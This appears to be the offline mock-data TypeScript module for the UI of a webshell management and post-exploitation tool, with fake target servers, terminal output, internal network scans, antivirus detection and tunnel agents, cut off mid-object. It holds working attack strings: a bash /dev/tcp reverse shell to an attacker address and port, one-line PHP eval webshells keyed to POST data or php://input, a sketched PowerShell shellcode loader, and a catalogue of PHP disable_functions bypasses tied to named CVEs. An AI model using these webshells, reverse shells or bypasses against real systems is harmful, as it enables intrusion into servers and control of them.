/**
 * 离线兜底数据。
 *
 * 作用：即使 Go 服务没起（比如把 dist 直接丢到静态服务器上演示），
 * UI 也能完整展示所有形态。数据与 spike-wails/internal/mock 保持一致的形状。
 */
import type {
  AVDetectResult,
  BypassExecResult,
  BypassMethodsResult,
  BypassProbeResult,
  Connection,
  DbConnection,
  DbDataResult,
  DbQueryResult,
  DbTable,
  FileEntry,
  FileList,
  MigrateImportResult,
  MigrateSourcesResult,
  NetstatResult,
  NetstatSection,
  OpenPortsResult,
  ProbeResult,
  ProcessListResult,
  RevShellGenerateResult,
  RevShellHistory,
  RevShellMethods,
  ScanResult,
  SegmentsResult,
  SysInfoResult,
  WebshellConnectResult,
  WebshellGenerateResult,
  WebshellOptionsResult,
  WebshellUploadResult,
  AgentGenerateResult,
  AgentHandshakeResult,
  AgentLogsResult,
  AgentTunnelInfo,
  AgentTunnelStartResult,
  AgentUploadResult,
} from './types'

const C: Connection[] = [
  { id: 1, name: '生产 Web-01', url: 'https://web01.example.com/upload.aspx', type: 'ASPX', group: '生产', status: 'online', latencyMs: 42, lastSeen: '2 分钟前' },
  { id: 2, name: '生产 Web-02', url: 'https://web02.example.com/api/v2', type: 'JSP', group: '生产', status: 'online', latencyMs: 87, lastSeen: '12 秒前' },
  { id: 3, name: '测试环境', url: 'http://10.10.3.21/uploads/a.php', type: 'PHP', group: '内网', status: 'online', latencyMs: 12, lastSeen: '刚刚' },
  { id: 4, name: 'CRM 系统', url: 'https://crm.example.com/images/b.jsp', type: 'JSP', group: '生产', status: 'offline', latencyMs: 0, lastSeen: '3 天前' },
  { id: 5, name: 'OA 附件服务', url: 'http://10.10.3.55/UploadFile.asp', type: 'ASP', group: '内网', status: 'checking', latencyMs: 0, lastSeen: '检测中' },
  { id: 6, name: '大数据平台', url: 'http://10.10.8.7:8080/axis2/services', type: 'ASMX', group: '内网', status: 'online', latencyMs: 31, lastSeen: '1 分钟前' },
  { id: 7, name: '门户站点', url: 'https://portal.example.com/ashx/handler.ashx', type: 'ASHX', group: '生产', status: 'online', latencyMs: 55, lastSeen: '5 分钟前' },
  { id: 8, name: '客户 A 备份站', url: 'http://203.0.113.44/stat.php', type: 'PHP', group: '外部', status: 'offline', latencyMs: 0, lastSeen: '11 天前' },
  { id: 9, name: 'CI 构建机', url: 'http://10.10.3.90:8080/jenkins', type: 'JSP', group: '内网', status: 'online', latencyMs: 19, lastSeen: '30 秒前' },
  { id: 10, name: '旧版商城', url: 'https://shop.example.com/admin/inc.php', type: 'PHP', group: '生产', status: 'online', latencyMs: 120, lastSeen: '8 分钟前' },
]

export const fakeConnections = (): Connection[] => C

export function fakeFiles(path: string): FileList {
  if (path !== '/') return { path, entries: noise(path, 20_000), total: 20_000 }
  const dir = (name: string): FileEntry => ({ name, dir: true, size: 0, mtime: '2026-07-10 12:31', perms: 'drwxr-xr-x', owner: 'root', symlink: false })
  const entries: FileEntry[] = [
    'bin', 'boot', 'dev', 'etc', 'home', 'lib', 'opt', 'proc', 'root', 'srv', 'tmp', 'usr', 'var', 'www',
  ].map(dir)
  entries.push(
    { name: '.bash_history', dir: false, size: 12_864, mtime: '2026-10-18 07:31', perms: '-rw-------', owner: 'root', symlink: false },
    { name: '.bashrc', dir: false, size: 3_277, mtime: '2026-10-14 12:31', perms: '-rw-r--r--', owner: 'root', symlink: false },
    { name: 'core.12871', dir: false, size: 234_881_024, mtime: '2026-10-16 08:31', perms: '-rw-------', owner: 'root', symlink: false },
    { name: 'docker-compose.yml', dir: false, size: 2_871, mtime: '2026-10-18 02:31', perms: '-rw-r--r--', owner: 'deploy', symlink: false },
    { name: 'install.sh', dir: false, size: 5_312, mtime: '2026-10-15 12:31', perms: '-rwxr-xr-x', owner: 'root', symlink: false },
    { name: 'nginx.conf', dir: false, size: 4_293, mtime: '2026-10-17 06:31', perms: '-rw-r--r--', owner: 'root', symlink: false },
    { name: 'mysql.sock', dir: false, size: 0, mtime: '2026-10-18 10:31', perms: 'srwxrwxrwx', owner: 'mysql', symlink: false },
    { name: 'note.txt', dir: false, size: 140, mtime: '2026-10-18 08:31', perms: '-rw-r--r--', owner: 'deploy', symlink: false },
    { name: 'release-2026.09.tar.gz', dir: false, size: 104_857_600, mtime: '2026-10-07 12:31', perms: '-rw-r--r--', owner: 'deploy', symlink: false },
    { name: 'www', dir: false, size: 0, mtime: '2026-03-12 12:31', perms: 'lrwxrwxrwx', owner: 'root', symlink: true },
  )
  return { path: '/', entries, total: entries.length }
}

function noise(path: string, n: number): FileEntry[] {
  let seed = 2166136261
  for (const ch of path) seed = (seed ^ ch.charCodeAt(0)) * 16777619
  const rnd = () => ((seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff)
  const exts = ['php', 'jsp', 'aspx', 'asp', 'csv', 'log', 'json', 'yaml', 'png', 'sql', 'gz', 'zip']
  const owners = ['www-data', 'root', 'deploy', 'mysql', 'ubuntu']
  const perms = ['-rw-r--r--', '-rw-r-----', '-rwxr-xr-x', '-rw-------']
  const out: FileEntry[] = []
  const base = Date.now() - 6 * 3600_000
  for (let i = 0; i < n; i++) {
    if (i % 13 === 0) {
      out.push({ name: `module-${String(i / 13).padStart(4, '0')}`, dir: true, size: 0, mtime: ts(base - rnd() * 2e10), perms: 'drwxr-xr-x', owner: owners[Math.floor(rnd() * owners.length)]!, symlink: false })
      continue
    }
    out.push({
      name: `asset_${String(i).padStart(5, '0')}_${(i * 2654435761 % 0xffffff).toString(16).padStart(6, '0')}.${exts[Math.floor(rnd() * exts.length)]}`,
      dir: false,
      size: Math.floor(rnd() * 48 * 1024 * 1024) + 128,
      mtime: ts(base - rnd() * 2e10),
      perms: perms[Math.floor(rnd() * perms.length)]!,
      owner: owners[Math.floor(rnd() * owners.length)]!,
      symlink: false,
    })
  }
  return out
}

function ts(ms: number): string {
  const d = new Date(ms)
  const p = (x: number) => String(x).padStart(2, '0')
  return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())} ${p(d.getHours())}:${p(d.getMinutes())}`
}

export const fakeDbConnections = (card: string): DbConnection[] =>
  card
    ? [{ id: -1, card, name: '演示库（离线）', type: 'mysql', host: '127.0.0.1', port: 3306, database: 'demo', username: 'root', password: '' }]
    : []

export const fakeDbTables = (): DbTable[] =>
  ['users', 'orders', 'order_items', 'products', 'sessions', 'payments', 'audit_logs', 'settings'].map((name) => ({
    name,
    schema: 'demo',
    type: 'TABLE',
  }))

export function fakeQuery(sql: string): DbQueryResult {
  const s = sql.toLowerCase()
  const grid = (columns: string[], rows: (string | null)[][]): DbQueryResult => ({
    success: true,
    isResultSet: true,
    columns,
    rows,
    rowCount: rows.length,
    elapsedMs: 9,
  })
  if (s.includes('users')) {
    return grid(
      ['id', 'username', 'email', 'role', 'created_at'],
      [
        ['1', 'admin', 'admin@example.com', 'administrator', '2024-03-11 09:12:04'],
        ['2', 'deploy', 'deploy@example.com', 'operator', '2024-06-02 14:31:55'],
        ['3', 'auditor', 'audit@example.com', 'readonly', '2025-01-20 11:02:13'],
        ['4', 'support', 'help@example.com', 'support', '2025-04-08 16:44:27'],
        ['5', 'analyst', 'data@example.com', 'readonly', '2025-09-17 08:20:41'],
      ],
    )
  }
  if (s.includes('orders')) {
    return grid(
      ['id', 'user_id', 'amount', 'currency', 'status', 'created_at'],
      [
        ['90121', '1', '1299.00', 'CNY', 'paid', '2026-10-18 09:41:12'],
        ['90122', '3', '58.50', 'CNY', 'pending', '2026-10-18 09:44:03'],
        ['90123', '2', '399.00', 'CNY', 'paid', '2026-10-18 09:47:55'],
        ['90124', '5', '0.00', 'CNY', 'refunded', '2026-10-18 10:02:31'],
      ],
    )
  }
  return grid(['result', 'detail'], [['OK', '离线演示数据：未识别的 SQL']])
}

export function fakeDbTableData(table: string): DbDataResult {
  const q = fakeQuery(`select * from ${table}`)
  return {
    success: true,
    columns: q.columns ?? [],
    rows: q.rows ?? [],
    rowCount: q.rowCount ?? 0,
    sql: `SELECT * FROM \`${table}\` LIMIT 100 OFFSET 0`,
    offset: 0,
    limit: 100,
  }
}

/** 离线终端：命令 → 假输出 */
export function fakeScript(cmd: string): string[] {
  const c = cmd.trim()
  if (!c) return ['Linux web01 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux', '', ' 系统时间: 2026-10-18 10:24:31 UTC', ' 运行时长: 137 天 6 小时 12 分']
  if (c.includes('whoami')) return ['www-data']
  if (c.includes('uname')) return ['Linux web01 5.15.0-91-generic #101-Ubuntu SMP Tue Sep 9 10:41:52 UTC 2026 x86_64 GNU/Linux']
  if (c.startsWith('ls'))
    return [
      'total 48',
      'drwxr-xr-x  6 www-data www-data 4096 Oct 18 09:12 .',
      'drwxr-xr-x 14 root     root     4096 Sep 30 22:04 ..',
      '-rw-r--r--  1 www-data www-data  412 Oct 12 08:31 index.php',
      'drwxr-xr-x  4 www-data www-data 4096 Oct 17 19:22 assets',
      'drwxrwxr-x  2 deploy   deploy   4096 Oct 18 09:12 cache',
      '-rw-r-----  1 deploy   deploy   2140 Oct 18 09:40 config.yaml',
    ]
  if (c.includes('id')) return ['uid=33(www-data) gid=33(www-data) groups=33(www-data)']
  if (c.includes('date')) return ['2026年 10月 18日 星期日 10:24:31 UTC']
  return [c, 'bash: 离线演示环境：该命令未定义', '提示: 试试 whoami / uname -a / ls -la / id / date']
}

// ---- Stage 7：系统信息 / 内网 / 安全（离线演示）----

export const fakeSysInfo = (): SysInfoResult => ({
  success: true,
  info: [
    'Hostname: web01',
    'OS: Linux 5.15.0-91-generic',
    'User: www-data',
    'PHP: 8.1.2',
    'Server: Apache/2.4.52 (Ubuntu)',
    'DocRoot: /var/www/html',
    'Arch: x86_64',
    'TempDir: /tmp',
  ].join('\n'),
  infoHtml: '',
})

export function fakeProbe(kind: 'ping' | 'dns', targets: string): ProbeResult {
  const list = targets
    .split(',')
    .map((t) => t.trim())
    .filter(Boolean)
  const lines = list.map((t, i) =>
    kind === 'ping' ? `${t}: ${i === 0 ? '可达' : '不可达'}` : `${t}: ${i % 2 === 0 ? '解析成功' : '解析失败'}`,
  )
  return {
    success: lines.length > 0,
    reachable: lines.length > 0,
    message: lines.join('\n') || '目标不能为空',
  }
}

export const fakeScan = (): ScanResult => ({
  success: true,
  hosts: [
    { ip: '192.168.1.1', ttl: 250, os: 'Router', deviceType: '网络设备' },
    { ip: '192.168.1.10', ttl: 128, os: 'Windows', deviceType: 'Windows 主机' },
    { ip: '192.168.1.23', ttl: 64, os: 'Linux', deviceType: 'Linux 主机' },
  ],
  message: '扫描完成，发现 3 台存活主机（离线演示）',
})

export const fakePorts = (ip: string): OpenPortsResult => ({
  success: true,
  ip,
  openPorts: [22, 80, 3306],
  message: '端口扫描完成，开放 3 个端口（离线演示）',
})

export const fakeSegments = (): SegmentsResult => ({
  success: true,
  segments: [
    { network: '192.168.1.0', netmask: '255.255.255.0', cidr: '/24', gateway: '192.168.1.1', source: '自动发现', full: '192.168.1.0/24' },
    { network: '10.8.0.0', netmask: '255.255.0.0', cidr: '/16', gateway: '10.8.0.1', source: '自动发现', full: '10.8.0.0/16' },
  ],
  message: '探测完成，共发现 2 个网段（离线演示）',
})

export const fakeAV = (): AVDetectResult => ({
  success: true,
  detected: [
    { name: 'Windows Defender', processes: ['MsMpEng.exe'], url: 'https://www.microsoft.com/en-us/windows/features' },
    { name: '火绒安全', processes: ['HipsMain.exe', 'HipsDaemon.exe'], url: 'https://www.huorong.cn/' },
  ],
  message: '检测到 2 个杀软（离线演示）',
})

export const fakeProcesses = (): ProcessListResult => ({
  success: true,
  processes: [
    { name: 'MsMpEng.exe', displayName: 'Windows Defender', displayNameEn: 'Windows Defender', pid: '3210', category: 'av', tag: 'red', isAV: true, antivirusName: 'Windows Defender' },
    { name: 'HipsMain.exe', displayName: '火绒安全', displayNameEn: 'Huorong', pid: '4488', category: 'av', tag: 'red', isAV: true, antivirusName: '火绒安全' },
    { name: 'Xshell.exe', displayName: 'Xshell', displayNameEn: 'Xshell', pid: '7788', category: 'dev', tag: 'yellow', isAV: false, antivirusName: '' },
    { name: 'svchost.exe', displayName: 'svchost.exe', displayNameEn: 'svchost.exe', pid: '1120', category: 'sys', tag: 'none', isAV: false, antivirusName: '' },
  ],
  raw: '（离线演示：进程列表原始输出不可用）',
})

const fakeNetstatSections: NetstatSection[] = [
  {
    title: '网络接口信息',
    output: [
      'eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500',
      '        inet 192.168.1.10  netmask 255.255.255.0  broadcast 192.168.1.255',
    ].join('\n'),
  },
  {
    title: '监听端口',
    output: [
      '  TCP    0.0.0.0:80      0.0.0.0:*       LISTENING       4',
      '  TCP    0.0.0.0:443     0.0.0.0:*       LISTENING       4',
      '  TCP    127.0.0.1:3306  0.0.0.0:*       LISTENING       902',
    ].join('\n'),
  },
  {
    title: '活动连接',
    output: '  TCP    192.168.1.10:3389    192.168.1.55:51820      ESTABLISHED     1120',
  },
  { title: '路由表', output: 'default via 192.168.1.1 dev eth0' },
  { title: 'DNS配置', output: 'nameserver 8.8.8.8' },
  { title: 'ARP表', output: '192.168.1.1  ether  aa:bb:cc:dd:ee:ff  C  eth0' },
]

export const fakeNetstat = (): NetstatResult => ({
  success: true,
  output: fakeNetstatSections
    .map((s) => `========== ${s.title} ==========\n${s.output}`)
    .join('\n\n'),
  sections: fakeNetstatSections,
})

// ---- Stage 8：反弹 Shell（离线演示）----

export const fakeRevshellMethods = (): RevShellMethods => ({
  success: true,
  linux: ['Base64编码反弹', 'Hex编码反弹', '环境变量混淆', '/dev/tcp伪文件', '管道反弹Shell', 'Python编码反弹', 'Perl反弹Shell', 'Ruby反弹Shell', 'PHP编码反弹', 'socat反弹', 'mkfifo管道反弹', '/proc/self混淆', '字符串拆分混淆', 'base32编码反弹', 'awk反弹Shell', 'xxd管道反弹', '双重Base64编码', 'tee反弹Shell'],
  windows: ['PowerShell Base64编码', 'PowerShell 分段编码', 'PowerShell 变量拆分', 'PowerShell IEX执行', 'PowerShell COM对象', 'PowerShell 隐藏窗口', 'PowerShell 分块编码', 'PowerShell 隐藏进程', 'PowerShell Mimikatz风格', 'PowerShell 反射加载', 'PowerShell 命令混淆', 'Mshta VBScript', 'Rundll32反弹', 'CMD ncat反弹', 'VBScript老派反弹', 'JScript反弹', 'certutil编码反弹', 'regsvr32白利用', 'MSBuild C#反弹', 'odbcconf反弹', 'cmstp配置文件', 'waitfor持久化', 'Python Windows', 'Node.js Windows', 'Go语言反弹'],
})

export function fakeRevshellGenerate(body: Record<string, unknown>): RevShellGenerateResult {
  const cat = String(body.category ?? 'normal')
  if (cat === 'cs') {
    const local = String(body.csShellcodePath ?? '').trim()
    if (!local) return { success: false, message: '请选择 CS raw Shellcode 文件（.bin）' }
    const name = local.split(/[\\/]/).pop() || 'payload.bin'
    const remotePath = `C:/asp/aspartame/cs_demo123456.bin`
    const script = `$ErrorActionPreference='Stop'\n$p='${remotePath}'\n$b=[IO.File]::ReadAllBytes($p)\nRemove-Item -Force -ErrorAction SilentlyContinue $p\nAdd-Type -TypeDefinition '…VirtualAlloc + CreateThread…'\n[CSL]::Run($b)\n`
    return { success: true, command: script, osDetected: 'windows', interpreter: 'powershell.exe', remotePath, shellcodeName: name, shellcodeSize: 0, background: true }
  }
  const ip = String(body.ip ?? '10.0.0.1')
  const port = String(body.port ?? '4444')
  if (cat === 'msf') return { success: true, command: `eval(base64_decode('…msf meterpreter stager → ${ip}:${port}…'));` }
  return { success: true, command: `# 离线演示 payload（${cat}）\nbash -i >& /dev/tcp/${ip}/${port} 0>&1` }
}

export const fakeRevshellHistory = (): RevShellHistory => ({
  success: true,
  entries: [{ ip: '10.0.0.1', port: '4444', type: 'normal', lastUsed: '2026-10-19 00:12' }],
  last: { ip: '10.0.0.1', port: '4444', type: 'normal', lastUsed: '2026-10-19 00:12' },
})

// ---- Stage 8：PHP disable_functions 绕过（离线演示）----

const bypassDemoMethods: BypassMethodsResult['methods'] = [
  { id: 'direct_exec', label: '直接执行 (基线)', category: 'direct', note: '不做绕过，直接用 webshell 自身的执行能力。' },
  { id: 'm_proc_open', label: 'proc_open', category: 'direct', versionHint: 'PHP 5.3+', note: '未禁用时的首选，支持管道与重定向' },
  { id: 'm_preg_e', label: 'preg_replace /e', category: 'eval', requiresPrimitive: 'preg_replace', versionHint: 'PHP 5.x ~ 7.0', note: '把命令塞进替换串，由 /e 修饰符当 PHP 代码执行' },
  { id: 'm_preg_cb', label: 'preg_replace_callback + create_function', category: 'eval', requiresPrimitive: 'create_function', versionHint: 'PHP < 8.0', note: '/e 不可用时的替代：create_function 生成函数体再回调' },
  { id: 'm_assert', label: 'assert() 字符串求值', category: 'eval', requiresPrimitive: 'assert', versionHint: 'PHP < 7.2', note: 'PHP 7.2+ assert 不再求值，需退回其它手法' },
  { id: 'm_cufa', label: 'call_user_func_array', category: 'eval', requiresPrimitive: 'call_user_func', versionHint: 'PHP 5.4+', note: '把 system 之类放进数组里调用' },
  { id: 'm_usort', label: 'usort 回调注入', category: 'eval', requiresPrimitive: 'call_user_func', versionHint: 'PHP 5+', note: '利用 usort 的回调参数执行代码' },
  { id: 'm_eval', label: 'eval() 直接求值', category: 'eval', requiresPrimitive: 'eval', versionHint: '全部版本', note: '最朴素的一条' },
  { id: 'm_ffi', label: 'FFI → libc popen()', category: 'ext', requiresPrimitive: 'ffi', versionHint: 'PHP 7.4+ / 需启用 FFI', note: 'FFI::cdef 调 libc popen 捕获命令输出，不依赖任何被禁函数；popen 不可用时退回 system + 临时文件' },
  { id: 'm_ldpreload', label: 'putenv + LD_PRELOAD 劫持', category: 'mem', requiresPrimitive: 'putenv', versionHint: 'Linux / CGI 模式', note: '上传 .so 后用 LD_PRELOAD 覆盖 system()，需要 putenv 未被禁' },
  { id: 'm_shock', label: 'ShellShock（CVE-2014-6271）', category: 'mem', requiresPrimitive: 'putenv', versionHint: 'Linux / /bin/sh 指向存在漏洞的 bash', note: 'putenv 注入恶意 bash 函数，error_log/mail 触发 sendmail 链执行命令' },
  { id: 'm_modcgi', label: 'Apache Mod CGI', category: 'cgi', versionHint: 'Apache + CGI / .htaccess 生效', note: '写 .htaccess 与 CGI 脚本，再经 HTTP 访问脚本执行命令' },
  { id: 'm_fpm', label: 'PHP-FPM FastCGI', category: 'fpm', versionHint: 'FPM 监听 Unix Socket', note: '构造 FastCGI 请求直接打到 FPM，绕过 php.ini 的 disable_functions' },
  { id: 'm_fpm_ext', label: 'FastCGI 加载恶意扩展（FuckFastCGI）', category: 'fpm', requiresPrimitive: 'fsockopen', needsExtension: true, versionHint: 'Linux / PHP-FPM + 与目标 ABI 匹配的扩展 .so', note: '经 PHP_ADMIN_VALUE 设置 extension_dir/extension 加载扩展，调用 hello_world() 执行命令' },
  { id: 'm_gcuaf', label: 'PHP 7 GC UAF', category: 'mem', requiresPrimitive: 'unserialize', versionHint: 'PHP 7.0 ~ 7.3 / Linux x64', note: 'unserialize + gc_collect_cycles 触发 UAF，定位 zif_system 的 handler 后执行命令' },
  { id: 'm_jsonuaf', label: 'PHP 7 Json Serializer UAF', category: 'mem', requiresPrimitive: 'json_encode', versionHint: 'PHP 7.1 ~ 7.3（7.2 < 7.2.19 / 7.3 < 7.3.6）', note: 'json_encode + JsonSerializable 触发 UAF，定位 zif_system 的 handler 后执行命令' },
  { id: 'm_btuaf', label: 'PHP 7 Backtrace UAF', category: 'mem', requiresPrimitive: 'debug_backtrace', versionHint: 'PHP 7.0 ~ 7.4（7.3 < 7.3.15 / 7.4 < 7.4.3）', note: 'debug_backtrace 返回已释放变量的引用触发 UAF，定位 zif_system 的 handler 后执行命令' },
  { id: 'm_filteruaf', label: 'PHP 7/8 php://filter UAF（Bug #54350）', category: 'mem', requiresPrimitive: 'stream_filter_register', versionHint: 'PHP 7.0 ~ 8.0（7.4 < 7.4.26 / 8.0 < 8.0.13）', note: '用户流过滤器回调里制造悬空字符串，伪造 Closure 的 handler 为 zif_system 执行命令' },
  { id: 'm_concat', label: 'PHP 7.3~8.1 字符串拼接 UAF（Bug #81705）', category: 'mem', requiresPrimitive: 'set_error_handler', versionHint: 'PHP 7.3 ~ 8.1（8.2+ 模块 API 不匹配）', note: '利用数组/字符串扩容后的悬空 HashTable 字符串，伪造 Closure 的 handler 为 zif_system 执行命令' },
  { id: 'm_iconv', label: 'iconv / gconv-modules 劫持', category: 'mem', requiresPrimitive: 'putenv', versionHint: 'Linux / 需可写目录与 .so', note: '上传 gconv 模块与 gconv-modules，putenv GCONV_PATH 后触发 iconv 加载恶意 .so' },
  { id: 'm_iconv1', label: 'iconv bypass 1（iconv_strlen）', category: 'mem', requiresPrimitive: 'putenv', versionHint: 'Linux / iconv() 被禁但 iconv_strlen 可用', note: '与 iconv 同原理，优先经 iconv_strlen 触发 gconv 加载' },
  { id: 'm_iconv2', label: 'iconv bypass 2（php://filter）', category: 'mem', requiresPrimitive: 'putenv', versionHint: 'Linux / iconv() 与 iconv_strlen 均被禁', note: '通过 php://filter/convert.iconv 触发 gconv 加载，不依赖 iconv()/iconv_strlen' },
  { id: 'm_com', label: 'COM 组件（WScript.Shell）', category: 'ext', requiresPrimitive: 'com', versionHint: 'Windows / 需启用 COM 扩展', note: "new COM('WScript.Shell')->Exec 执行 cmd.exe，不依赖任何被禁命令函数" },
  { id: 'm_imagick', label: 'ImageMagick（ImageTragick）', category: 'ext', requiresPrimitive: 'imagick', versionHint: '需 Imagick 扩展 / MVG delegate 未受限', note: '构造 MVG 的 fill url(...|命令) 注入 delegate，命令输出重定向到临时文件' },
  { id: 'm_pcntl', label: 'pcntl_exec', category: 'ext', requiresPrimitive: 'pcntl_exec', versionHint: 'Linux / 启用 pcntl 扩展', note: 'fork 子进程后用 pcntl_exec 启动 /bin/sh 执行命令，输出写入临时文件' },
  { id: 'm_expect', label: 'expect_popen', category: 'ext', requiresPrimitive: 'expect_popen', versionHint: 'Linux / 启用 expect 扩展', note: '在 PTY 中执行命令并读取输出，不依赖 system 等被禁函数' },
  { id: 'm_imap', label: 'imap_open 注入（CVE-2018-19518）', category: 'ext', requiresPrimitive: 'imap_open', versionHint: 'Linux / imap 扩展 + imap.enable_insecure_rsh=1', note: '把 -oProxyCommand 注入 mailbox，imap_open 经 ssh/rsh 执行命令' },
  { id: 'm_cve20244577', label: 'Windows PHP-CGI 参数注入（CVE-2024-4577）', category: 'cgi', requiresPrimitive: 'fsockopen', versionHint: 'Windows PHP-CGI < 8.1.29 / 8.2.20 / 8.3.8', note: '用 %ADd 注入 -d 参数，经 auto_prepend_file=php://input 执行命令' },
]

export const fakeBypassMethods = (): BypassMethodsResult => ({
  success: true,
  methods: bypassDemoMethods,
})

export const fakeBypassProbe = (name: string): BypassProbeResult => ({
  success: true,
  disabledFunctions: 'system,exec,passthru,shell_exec',
  openBasedir: '/var/www/html',
  version: '5.6.40',
  os: `Linux web01 5.15.0 (离线演示 · ${name})`,
  extensions: 'Core,curl,json,mbstring,openssl',
  workingPrimitives: ['proc_open', 'popen', 'putenv', 'fopen', 'create_function', 'call_user_func', 'assert', 'eval', 'preg_replace'],
  availableMethods: bypassDemoMethods.filter((m) => m.id !== 'm_ffi'),
  execFunction: 'proc_open',
  directFunctions: ['proc_open', 'popen'],
  message: '离线演示：环境为模拟数据',
})

export const fakeBypassExec = (method: string, command: string): BypassExecResult => ({
  success: true,
  method,
  payload: method === 'direct_exec' ? command : `$c=base64_decode('…');/* ${method} 离线演示 payload */`,
  result: `uid=33(www-data) gid=33(www-data) groups=33(www-data)\n（离线演示：${command} 的模拟输出）`,
})

// ---- Stage 8：Webshell 生成器（离线演示）----

const demoLangs = ['PHP', 'JSP', 'JSPX', 'ASP', 'ASPX', 'ASHX', 'ASMX']
// 与后端 generator.supportedEncrypts 保持一致：后端生成不了/连不上的组合这里也不展示。
const demoEncryptsByLang: Record<string, string[]> = {
  PHP: ['EVAL', 'INPUT_EVAL', 'BASE58', 'ASCII', 'XOR', 'ECDH', 'ECDH_XOR', 'MAGIC', 'MAGIC_XOR'],
  JSP: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'ECDH', 'MAGIC', 'MAGIC_XOR'],
  JSPX: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'ECDH', 'MAGIC', 'MAGIC_XOR', 'EXEC'],
  ASP: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'ECDH', 'MAGIC', 'MAGIC_XOR'],
  ASPX: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'EXEC', 'ECDH', 'MAGIC', 'MAGIC_XOR'],
  ASHX: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'EXEC', 'MAGIC', 'MAGIC_XOR'],
  ASMX: ['EVAL', 'BASE58', 'ASCII', 'XOR', 'EXEC', 'MAGIC', 'MAGIC_XOR'],
}
const demoEncryptLabels: Record<string, string> = {
  EVAL: 'eval',
  INPUT_EVAL: 'input_eval',
  BASE58: 'Base58',
  ROT13: 'ROT13',
  XOR: 'XOR',
  ASCII: 'ASCII',
  HEX: 'HEX',
  ECDH: 'ECDH',
  ECDH_XOR: 'ECDH_XOR',
  MAGIC: 'MAGIC',
  MAGIC_XOR: 'MAGIC_XOR',
  EXEC: 'Exec',
}

export const fakeWebshellOptions = (): WebshellOptionsResult => ({
  success: true,
  combinations: demoLangs.flatMap((l) =>
    (demoEncryptsByLang[l] ?? ['EVAL']).map((e) => ({
      lang: l,
      langDisplay: l,
      encrypt: e,
      encryptDisplay: demoEncryptLabels[e] ?? e,
      ext: '.' + l.toLowerCase(),
    })),
  ),
})

export function fakeWebshellGenerate(body: Record<string, unknown>): WebshellGenerateResult {
  const lang = String(body.lang ?? 'PHP')
  const encrypt = String(body.encrypt ?? 'EVAL')
  const isMagic = encrypt === 'MAGIC' || encrypt === 'MAGIC_XOR'
  const isKeyed = encrypt === 'ECDH' || isMagic
  const phpEval = lang === 'PHP' && encrypt === 'EVAL'
  const phpInputEval = lang === 'PHP' && encrypt === 'INPUT_EVAL'
  const evalPassword = String(body.password ?? 'aspartame') || 'aspartame'
  return {
    success: true,
    lang,
    langDisplay: lang,
    encrypt,
    encryptDisplay: encrypt,
    ext: '.' + lang.toLowerCase(),
    filename: `shell_${lang.toLowerCase()}_${encrypt.toLowerCase()}.${lang.toLowerCase()}`,
    hmacKeyBase64: isKeyed ? 'vG9kYXNhc3BhcnRhbWVkZW1va2V5MDAwMDAwMDAwMDA=' : undefined,
    // 素数只对 PHP/JSP(JSPX) 的 MAGIC 系有（ASP=X25519、C#=P-256 均无）
    magicPrimeHex: isMagic && ['PHP', 'JSP', 'JSPX'].includes(lang) ? 'ab'.repeat(256) : undefined,
    magicRootHex: undefined,
    magicRootPath: undefined,
    code:
      (lang === 'PHP' ? '<?php\n' : '<%--\n') +
      `// 离线演示：${lang} / ${encrypt} 模板（真实生成由 Go 服务端完成）\n` +
      (isKeyed ? `// Aspartame ${encrypt} key (32 bytes, base64): vG9kYXNhc3BhcnRhbWVkZW1va2V5MDAwMDAwMDAwMDA=\n` : '') +
      (phpEval
        ? `@eval($_POST['${evalPassword}']);\n`
        : phpInputEval
          ? "$input = file_get_contents('php://input');\n@eval($input);\n"
          : lang === 'PHP'
            ? '$input = file_get_contents(\'php://input\');\n@eval($input);\n'
            : '%>\n'),
  }
}

export const fakeWebshellUpload = (body: Record<string, unknown>): WebshellUploadResult => ({
  success: true,
  message: '离线演示：已模拟上传',
  remotePath: `${String(body.path ?? '/var/www/html')}/${String(body.filename ?? 'shell.php')}`,
  filename: String(body.filename ?? 'shell.php'),
  size: String(body.code ?? '').length,
})

export const fakeWebshellConnect = (body: Record<string, unknown>): WebshellConnectResult => ({
  success: true,
  message: '离线演示：卡片已建（未真正连接）',
  created: true,
  os: 'linux',
  lastOnlineTime: String(body.name ?? ''),
})

// ---- Stage 8：Agent 隧道（离线演示）----

export const fakeAgentGenerate = (name: string): AgentGenerateResult => ({
  success: true,
  filename: 'a_php_demo01.php',
  agentUrl: `http://demo.example.com/a_php_demo01.php`,
  aesKeyBase64: 'ZGVtby1hZXMta2V5LTE2Qg==',
  ivBase64: 'ZGVtby1pdi0xNkJ5dGU=',
  hmacKeyBase64: 'ZGVtby1obWFjLWtleS0zMi1ieXRlcy1sb25nISE=',
  sha256: '0'.repeat(64),
  lang: 'PHP',
  source: `<?php // 离线演示：${name} 的 agent 模板（真实生成由 Go 服务端完成）\n$aes = base64_decode('…');\n`,
})

export const fakeAgentUpload = (name: string, dir: string): AgentUploadResult => ({
  ...fakeAgentGenerate(name),
  remotePath: `${dir || '/var/www/html'}/a_php_demo01.php`,
  message: '离线演示：已模拟上传',
})

export const fakeAgentHandshake = (): AgentHandshakeResult => ({
  success: true,
  reachable: true,
  stateful: true,
  maxChannels: 64,
  impl: 'demo',
  raw: 'AAP/2 stateful=1 maxch=64 impl=demo（离线演示）',
})

export const fakeAgentTunnelStart = (): AgentTunnelStartResult => ({
  success: true,
  message: 'SOCKS5 已监听 127.0.0.1:1080（离线演示）',
  localPort: 1080,
  stateful: true,
  impl: 'demo',
})

export const fakeAgentTunnels = (): AgentTunnelInfo[] => [
  {
    url: 'http://demo.example.com/a_php_demo01.php',
    running: true,
    localPort: 1080,
    stateful: true,
    impl: 'demo',
    activeChannels: 2,
    totalRequests: 128,
    totalBytes: 65536,
    uptimeMs: 60000,
    lang: 'PHP',
  },
]

export const fakeAgentLogs = (): AgentLogsResult => ({
  lines: ['隧道启动: 本地端口 1080, agent=… stateful=true maxch=64 impl=demo', 'OPEN 10.0.0.8:3306 -> cid=1001', 'CLOSE cid=1001'],
})

// ---- Stage 9：迁移向导（离线演示）----

export const fakeMigrateSources = (): MigrateSourcesResult => ({
  dataDir: '/demo/data',
  dbPath: '/demo/data/aspartame.db',
